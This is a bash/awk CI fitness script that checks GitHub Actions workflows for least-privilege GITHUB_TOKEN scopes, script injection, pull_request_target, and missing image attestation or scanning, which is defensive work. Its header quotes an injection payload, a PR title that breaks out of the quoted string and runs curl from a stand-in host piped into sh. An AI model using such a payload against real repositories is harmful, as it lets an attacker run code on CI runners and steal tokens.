#!/usr/bin/env bash
# workflow-permissions-fitness.sh -- FAIL on a workflow that gives GITHUB_TOKEN
# more than it needs, or that lets event data become shell code.
#
# WHY. Every job gets a GITHUB_TOKEN. Unless the workflow says otherwise the
# token carries the repository default, which on older repos is read+write for
# everything; a compromised or malicious step (a hijacked action, a poisoned
# dependency) then writes code, tags, packages. GitHub's hardening guide says
# to grant the token least privilege, starting from `contents: read`;
# OpenSSF Scorecard "Token-Permissions" checks the same (top-level read-only,
# write only per job), and "Dangerous-Workflow" flags `pull_request_target`
# that checks out PR code and `${{ github.event.* }}` pasted into `run:`
# (the expression is expanded BEFORE the shell parses it, so a PR title of
# `"; curl evil|sh #` is executed). See notes/fronts/security-workflow-permissions.md
# in the production-skills repo.
#
# FAILS on:
#   1. a workflow file with no top-level `permissions:`;
#   2. `write-all`, anywhere, or any `write` scope at the top level (elevate
#      per job, never for the whole workflow);
#   3. a job with an elevated scope (`<scope>: write`) that no step of that job
#      justifies: the table ALLOW below maps scope -> actions that need it
#      (`id-token` -> an OIDC consumer, `attestations` -> the attest action,
#      `packages` -> a registry login/push). A scope with no row (contents,
#      pull-requests, issues, ...) is never allowed: extending the table is a
#      reviewed edit of this file;
#   4. `pull_request_target` as a trigger (it runs with write token + secrets
#      in the base repo context; no vended workflow needs it);
#   5. `${{ github.event.` or `${{ github.head_ref` inside a `run:` value or
#      block (pass it through `env:` and quote "$VAR" instead);
#   6. an IMAGE BUILD NOT ATTESTED BY DIGEST: a `docker/build-push-action` step
#      with no `id:`, or with no `actions/attest-build-provenance` / `actions/attest`
#      step in the same job whose `subject-digest:` is that step's
#      `steps.<id>.outputs.digest`. The shipped image, not only a PR binary, must
#      carry provenance bound to its digest (SLSA gap 1,
#      notes/fronts/security-image-attestation.md); a build whose digest nothing
#      consumes attests nothing;
#   9. AN ATTEST STEP IN THE SAME JOB AS A `run:` BUILD STEP (SLSA Build L3: the
#      build must not share a job, so not the OIDC token path, with the attestation).
#      A job holding `actions/attest` / `actions/attest-build-provenance` and a
#      `run:` that builds (go build/install, docker build, make, npm/pnpm/yarn,
#      cargo build, pip install, mvn, gradle, bazel, cmake, ...) is a FAIL: build in
#      one job (or a reusable workflow, build-attest.yaml) and attest in another.
#      `docker/build-push-action` (a `uses:` step) in the attesting job is the one
#      sanctioned shape: buildkit never sees the runner token.
#      Also refused in a job that attests OR holds `id-token: write`: ANY `run:` that executes a repo
#      script (`scripts/...`, `./x`, `make`) or downloads tooling (curl, wget, go install/run/get,
#      pip install, npm/pnpm/yarn, apt/brew install, sudo). Scans and verifiers run in a separate
#      read-only job bound by `needs.<job>.outputs.digest`; rule 8 accepts a same-job
#      `steps.<id>.outputs.digest` scan binding only in a job with no write scope.
#
#  10. `packages: write` OUTSIDE THE RELEASE PATH: held by (or granted, by a caller job, to a reusable workflow in)
#      any workflow not triggered by a tag push or a release. A reusable workflow holding it passes only when it
#      has at least one local caller and every caller is tag/release triggered. A PR/push/schedule run must not
#      be able to push an image.
#
# OPT-IN `--strict-run-exprs` adds a 7th rule: NO `${{ ... }}` of any kind inside a
# `run:` value or block (a matrix value, `github.base_ref`, `github.event_name` are
# not attacker-controlled today, but an expression pasted into a script is the injection
# SHAPE rule 5 forbids and every exception erodes it). Bind it in `env:` and use "$VAR".
# There is no allowlist: a constant needs no expression. A vended repo's own workflows may
# adopt the flag; production-skills runs its own with it (`make actionlint`).
#
# OPT-IN `--require-image-scan` adds an 8th rule: a workflow file with an image build
# must ALSO scan the BUILT image for known vulnerabilities, by the digest that is
# attested: (a) the building job exports `outputs: digest: ${{ steps.<id>.outputs.digest }}`,
# (b) a `run:` calls vuln-scan.sh, and (c) that scan gets
# `VULN_SCAN_IMAGE_DIGEST: ${{ needs.<job>.outputs.digest }}` (or a `steps.<id>.outputs.digest`).
# Removing the scan, or feeding it any other value (a sha, a tag), is a FAIL. Opt-in
# because it is a policy over this template's ci.yaml (vuln-scan.sh `image-scan` job).
#
# HONEST SCOPE: a line-oriented text pass over a 2-space-indented workflow, not
# a YAML parse; flow-style (`{ ... }`) jobs or steps are not understood. It does
# not look inside `actions/github-script` `script:` blocks, composite actions or
# reusable workflows called by `uses:`. `permissions: read-all` is accepted
# (read-only). A scan that finds no workflow file, or no job, FAILS.
#
#   workflow-permissions-fitness.sh                     scan .github/workflows/*.y*ml
#   workflow-permissions-fitness.sh dir [...]           scan *.y*ml under those dirs
#   workflow-permissions-fitness.sh --strict-run-exprs [dir ...]   also rule 7 (no expression in any run:)
#   workflow-permissions-fitness.sh --require-image-scan [dir ...]  also rule 8 (built image scanned by attested digest)
set -euo pipefail

strict=0
imgscan=0
while [[ "${1:-}" == --* ]]; do
  case "$1" in
    --strict-run-exprs) strict=1 ;;
    --require-image-scan) imgscan=1 ;;
    *) printf 'workflow-permissions-fitness: unknown flag %s\n' "$1" >&2; exit 2 ;;
  esac
  shift
done
dirs=("$@")
[[ ${#dirs[@]} -gt 0 ]] || dirs=(.github/workflows)

files=()
for d in "${dirs[@]}"; do
  [[ -d "$d" ]] || continue
  for f in "$d"/*.yaml "$d"/*.yml; do
    [[ -f "$f" ]] && files+=("$f")
  done
done
if [[ ${#files[@]} -eq 0 ]]; then
  printf 'workflow-permissions-fitness: no workflow files under %s -- a scan of nothing is not a clean scan.\n' "${dirs[*]}" >&2
  exit 1
fi

out=$(awk -v strict="$strict" -v imgscan="$imgscan" '
  function bad(msg) { printf "PERMS %s:%d  %s\n", FILENAME, FNR, msg; nbad++ }
  function reset(a) { split("", a) }
  function allowed(scope, action) { return index(" " ALLOW[scope] " ", " " action " ") > 0 }
  function flush_job(   s, i, j, want, hit) {
    if (job == "") return
    njobs++
    for (i = 1; i <= stepn; i++) if (isbuild[i]) {
      nbuilds++
      if (sid[i] == "") { bad("job " job ": docker/build-push-action step has no `id:` -- its digest output cannot be attested"); continue }
      want = "steps." sid[i] ".outputs.digest"; hit = 0
      for (j = 1; j <= stepn; j++) if (isattest[j] && index(attdig[j], want) > 0) hit = 1
      if (!hit) { npend++; pjob[npend] = job; psid[npend] = sid[i] }
      fbuilds++
      nbld++; bjob[nbld] = job; bsid[nbld] = sid[i]
      if (imgscan == 1 && index(joboutdig, "steps." sid[i] ".outputs.digest") == 0)
        bad("job " job ": image build `" sid[i] "` is not exported as `outputs: digest: ${{ steps." sid[i] ".outputs.digest }}`, so no scan job can judge the attested image (--require-image-scan)")
    }
    for (i = 1; i <= stepn; i++) if (isattest[i]) hasattest = 1
    if (hasattest && tolower(jobrun) ~ BUILDRE)
      bad("job " job ": an attest step shares the job with a `run:` build step -- the build could tamper with what is attested (SLSA Build L3): build in a separate job or reusable workflow and attest there (rule 9)")
    if ((hasattest || ("id-token" in jelev)) && tolower(jobrun) ~ EXECRE)
      bad("job " job ": a job that attests or holds `id-token: write` runs a repo script or downloads tooling in a `run:` step -- untrusted code beside the signing credential (SLSA Build L3): move that step to a separate read-only job bound by `needs.<job>.outputs.digest` (rule 9)")
    for (i = 1; i <= stepn; i++) if (isattest[i]) { nat++; atxt[nat] = attdig[i] }
    hasattest = 0; jobrun = ""
    el = 0; for (s in jelev) el = 1
    for (i = 1; i <= stepn; i++) if (sscan[i] && sdig[i] != "") { nscan++; sjob[nscan] = job; sdg[nscan] = sdig[i]; selev[nscan] = el }
    reset(sscan); reset(sdig)
    stepn = 0; reset(sid); reset(isbuild); reset(isattest); reset(attdig)
    for (s in jelev)
      if (!(s in ALLOW)) bad("job " job ": `" s ": write` has no row in the allowlist (never allowed here)")
      else {
        ok = jlocal
        for (a in juses) if (allowed(s, a)) ok = 1
        if (!ok) bad("job " job ": `" s ": write` but no step uses an action that needs it (" ALLOW[s] ")")
      }
    reset(jelev); reset(juses); job = ""; joboutdig = ""; jlocal = 0
  }
  function endfile() {
    flush_job()
    # rule 6, second form: the attest step may sit in ANOTHER job of the same file (the build job is
    # read-only; the attesting job holds the signing scopes and runs no build), bound by
    # `subject-digest: ${{ needs.<build-job>.outputs.digest }}`.
    for (pi = 1; pi <= npend; pi++) {
      ok6 = 0
      for (ai = 1; ai <= nat; ai++) if (index(atxt[ai], "needs." pjob[pi] ".outputs.digest") > 0) ok6 = 1
      if (!ok6) { printf "PERMS %s:1  job %s: image build `%s` has no attest step with `subject-digest: ${{ steps.%s.outputs.digest }}` (same job) or `${{ needs.%s.outputs.digest }}` (attesting job): the shipped image would carry no provenance\n", curfile, pjob[pi], psid[pi], psid[pi], pjob[pi]; nbad++ }
    }
    npend = 0; nat = 0
    # rule 8, PER FILE and PER BUILD: every image build needs a vuln-scan.sh `run:` STEP whose own
    # VULN_SCAN_IMAGE_DIGEST is the digest of that build (`steps.<id>.outputs.digest` in the same job, or
    # `needs.<build-job>.outputs.digest`). One scan never covers two builds; a scan of another digest covers none.
    if (imgscan == 1) for (bi = 1; bi <= nbld; bi++) {
      hit = 0; anyscan = 0
      for (si = 1; si <= nscan; si++) {
        anyscan = 1
        if ((sjob[si] == bjob[bi] && !selev[si] && index(sdg[si], "steps." bsid[bi] ".outputs.digest") > 0) || index(sdg[si], "needs." bjob[bi] ".outputs.digest") > 0) hit = 1
      }
      if (!hit) { printf "PERMS %s:1  image build `%s` (job %s) has no `run:` step calling vuln-scan.sh with VULN_SCAN_IMAGE_DIGEST bound to ITS digest: the built image is never scanned for known vulnerabilities (--require-image-scan)\n", curfile, bsid[bi], bjob[bi]; nbad++ }
    }
    nbld = 0; nscan = 0; fbuilds = 0
    if (!seen_top && FILENAME != "") { printf "PERMS %s:1  no top-level `permissions:` (the token falls back to the repo default)\n", FILENAME; nbad++ }
  }
  function perm_entry(scope, val, where) {
    if (val == "write") {
      if (where == "top") bad("top-level `" scope ": write` -- elevate per job, not for the whole workflow")
      else jelev[scope] = 1
    }
  }
  BEGIN {
    ALLOW["id-token"]     = "actions/attest-build-provenance actions/attest aws-actions/configure-aws-credentials google-github-actions/auth azure/login"
    ALLOW["attestations"] = "actions/attest-build-provenance actions/attest"
    ALLOW["packages"]     = "docker/login-action docker/build-push-action"
    # A JOB-level `uses: ./.github/workflows/<x>.y(a)ml` (full value, no path segments) is a local reusable
    # workflow: its OWN jobs are scanned by this same pass, the caller only grants (jlocal). Never a step-level
    # allowance: a local composite action (`uses: ./.github/actions/x`) in a write job stays refused.
    EXECRE = "(scripts/[a-z0-9_.-]+|(^|[[:space:];&|(])\\.\\/[a-z0-9_.-]+|curl|wget|go[[:space:]]+(install|run|get)|pip[0-9]?[[:space:]]+install|npm|pnpm|yarn|apt(-get)?[[:space:]]+install|brew[[:space:]]+install|sudo|(^|[^a-z0-9_-])make([^a-z0-9_-]|$))"
    BUILDRE = "(^|[^a-z0-9_-])(go[[:space:]]+(build|install)|docker[[:space:]]+(build|buildx)|make|npm[[:space:]]+(run|ci|install|build)|pnpm|yarn|cargo[[:space:]]+build|pip[0-9]?[[:space:]]+(install|wheel)|python[0-9]?[[:space:]]+-m[[:space:]]+build|mvn|gradle|bazel|cmake|tsc|webpack)([^a-z0-9_-]|$)"
  }
  FNR == 1 {
    if (NR > 1) endfile()
    curfile = FILENAME; nfiles++; seen_top = 0; injobs = 0; jind = 0; inrun = 0; inperm = 0; job = ""; reset(jelev); reset(juses)
  }
  /^[[:space:]]*$/ { next }
  /^[[:space:]]*#/ { next }
  {
    ind = match($0, /[^ ]/) - 1
    if (inrun) { if (ind > runind) { chk_inject($0); if (job != "") jobrun = jobrun "\n" $0; next } else inrun = 0 }
    if (inperm) {
      if (ind > permind) {
        v = $0; sub(/[[:space:]]+#.*$/, "", v)
        if (match(v, /^[[:space:]]*[A-Za-z-]+:[[:space:]]*[A-Za-z-]+[[:space:]]*$/)) {
          k = v; sub(/^[[:space:]]*/, "", k); split(k, kv, /:[[:space:]]*/)
          perm_entry(kv[1], kv[2], permwhere)
        }
        next
      } else inperm = 0
    }
    nc = $0; sub(/[[:space:]]+#.*$/, "", nc)
    if (nc ~ /pull_request_target/) bad("`pull_request_target` trigger (write token + secrets in the base context; never needed by a vended workflow)")
    if (nc ~ /write-all/) bad("`write-all` grants every scope")
    if (ind == 0 && nc ~ /^jobs:/) { flush_job(); injobs = 1; next }
    if (ind == 0 && nc ~ /^permissions:/) {
      seen_top = 1
      val = nc; sub(/^permissions:[[:space:]]*/, "", val)
      if (val == "") { inperm = 1; permind = 0; permwhere = "top" }
      next
    }
    if (injobs) {
      if (jind == 0 && ind > 0) jind = ind
      if (job != "" && ind == jind + 4 && nc ~ /^[[:space:]]*-[[:space:]]/) stepn++
      if (job != "" && stepn > 0 && nc ~ /^[[:space:]]*(-[[:space:]]+)?id:/ && ind == jind + ((nc ~ /^[[:space:]]*-/) ? 4 : 6)) {
        iv = nc; sub(/^[[:space:]]*(-[[:space:]]+)?id:[[:space:]]*/, "", iv); gsub(/["\047[:space:]]/, "", iv); sid[stepn] = iv
      }
      if (job != "" && stepn > 0 && nc ~ /^[[:space:]]*subject-digest:/) attdig[stepn] = nc
      if (job != "" && nc ~ /^[[:space:]]*digest:[[:space:]]*\$\{\{/) joboutdig = joboutdig " " nc
      if (job != "" && stepn > 0 && nc ~ /vuln-scan\.sh/ && nc ~ /run:/) sscan[stepn] = 1
      if (job != "" && stepn > 0 && nc ~ /^[[:space:]]*VULN_SCAN_IMAGE_DIGEST:[[:space:]]*\$\{\{.*\.outputs\.digest/) sdig[stepn] = nc
      if (ind == jind && nc ~ /^[[:space:]]+[A-Za-z0-9_-]+:[[:space:]]*$/) { flush_job(); job = nc; gsub(/[[:space:]:]/, "", job); next }
      if (job != "" && ind == jind + 2 && nc ~ /^[[:space:]]+permissions:/) {
        val = nc; sub(/^[[:space:]]+permissions:[[:space:]]*/, "", val)
        if (val == "") { inperm = 1; permind = ind; permwhere = "job" }
        next
      }
      if (nc ~ /^[[:space:]]*(-[[:space:]]+)?uses:/) {
        u = nc; sub(/^[[:space:]]*(-[[:space:]]+)?uses:[[:space:]]*/, "", u); gsub(/["\047]/, "", u); sub(/@.*$/, "", u)
        if (job != "" && ind == jind + 2 && nc !~ /^[[:space:]]*-/ && u ~ /^\.\/\.github\/workflows\/[^\/]+\.ya?ml$/ && u !~ /\.\./) jlocal = 1
        split(u, seg, "/"); if (job != "") juses[seg[1] "/" seg[2]] = 1
        if (job != "" && stepn > 0) {
          if (seg[1] "/" seg[2] == "docker/build-push-action") isbuild[stepn] = 1
          if (seg[1] "/" seg[2] == "actions/attest-build-provenance" || seg[1] "/" seg[2] == "actions/attest") isattest[stepn] = 1
        }
        next
      }
    }
    if (nc ~ /^[[:space:]]*(-[[:space:]]+)?run:/) {
      r = $0; sub(/^[[:space:]]*(-[[:space:]]+)?run:[[:space:]]*/, "", r)
      runind = ind + (($0 ~ /^[[:space:]]*-[[:space:]]+run:/) ? 2 : 0)
      sub(/[[:space:]]+#.*$/, "", nc); rv = nc; sub(/^[[:space:]]*(-[[:space:]]+)?run:[[:space:]]*/, "", rv)
      if (rv ~ /^[|>][-+0-9]*$/) inrun = 1
      else { chk_inject($0); if (job != "") jobrun = jobrun "\n" rv }
    }
  }
  function chk_inject(l) {
    if (l ~ /\$\{\{[[:space:]]*github\.(event\.|head_ref)/) bad("event data in `run:` (script injection): pass it via env: and quote \"$VAR\"")
    else if (strict == 1 && l ~ /\$\{\{/) bad("`${{ }}` expression in `run:` (strict: bind it in env: and quote \"$VAR\")")
  }
  END {
    endfile()
    printf "COUNT %d %d %d %d\n", nfiles + 0, njobs + 0, nbad + 0, nbuilds + 0
  }
' ${files[@]+"${files[@]}"})

count_line=$(printf '%s\n' "$out" | grep '^COUNT ' || true)
nf=$(printf '%s' "$count_line" | cut -d' ' -f2)
nj=$(printf '%s' "$count_line" | cut -d' ' -f3)
bad=$(printf '%s' "$count_line" | cut -d' ' -f4)
nb=$(printf '%s' "$count_line" | cut -d' ' -f5)
printf '%s\n' "$out" | grep -v '^COUNT ' >&2 || true

# Rule 10 (always on): `packages: write` is the registry push scope. It belongs to the RELEASE path only: a file
# that holds it must be triggered by a tag push or a release, or be a workflow_call-only file whose every local
# caller is such a workflow (and has at least one). A CI/PR/branch/schedule workflow that holds it, directly or by
# granting it to a reusable workflow it calls, FAILS (a PR run must not be able to push an image).
strip_c() { sed -E 's/[[:space:]]+#.*$//; /^[[:space:]]*#/d' "$1"; }
on_region() { strip_c "$1" | awk '/^jobs:/{exit} {print}'; }
rel_trig() { local r; r=$(on_region "$1"); grep -qE '^[[:space:]]+tags:|^[[:space:]]*release:|^on:.*(release|tags)' <<<"$r"; }
pk_bad=0
for f in ${files[@]+"${files[@]}"}; do
  ftxt=$(strip_c "$f")
  grep -qE '^[[:space:]]+packages:[[:space:]]*write' <<<"$ftxt" || continue
  rel_trig "$f" && continue
  fon=$(on_region "$f")
  if grep -qE 'workflow_call' <<<"$fon"; then
    base=$(basename "$f"); ncall=0; badcall=""
    for g in ${files[@]+"${files[@]}"}; do
      [[ "$g" == "$f" ]] && continue
      gtxt=$(strip_c "$g")
      grep -qE "uses:[[:space:]]*\./\.github/workflows/$base([[:space:]]|$)" <<<"$gtxt" || continue
      ncall=$((ncall+1)); rel_trig "$g" || badcall="$badcall $g"
    done
    if [[ "$ncall" -eq 0 ]]; then
      printf 'PERMS %s:1  `packages: write` in a reusable workflow that no tag/release workflow calls (the registry push scope belongs to the release path only)\n' "$f" >&2; pk_bad=$((pk_bad+1))
    elif [[ -n "$badcall" ]]; then
      printf 'PERMS %s:1  `packages: write` in a reusable workflow also called by a workflow that is not tag/release-triggered:%s\n' "$f" "$badcall" >&2; pk_bad=$((pk_bad+1))
    fi
  else
    printf 'PERMS %s:1  `packages: write` in a workflow that is not triggered by a tag push or a release (the registry push scope belongs to the release path only)\n' "$f" >&2; pk_bad=$((pk_bad+1))
  fi
done
bad=$((bad + pk_bad))

if [[ -z "$nj" || "$nj" -eq 0 ]]; then
  printf 'workflow-permissions-fitness: no job found in %d workflow file(s) -- a scan of nothing is not a clean scan.\n' "${#files[@]}" >&2
  exit 1
fi
if [[ "$bad" -gt 0 ]]; then
  printf 'workflow-permissions-fitness: FAIL -- %d finding(s) in %d workflow file(s).\n' "$bad" "$nf" >&2
  exit 1
fi
printf 'workflow-permissions-fitness: clean -- %d job(s) in %d workflow file(s), least-privilege token, no event data in run:%s, %d image build(s) attested by digest.\n' "$nj" "$nf" "$([[ "$strict" -eq 1 ]] && echo ' (strict: no expression in any run:)')" "$nb"
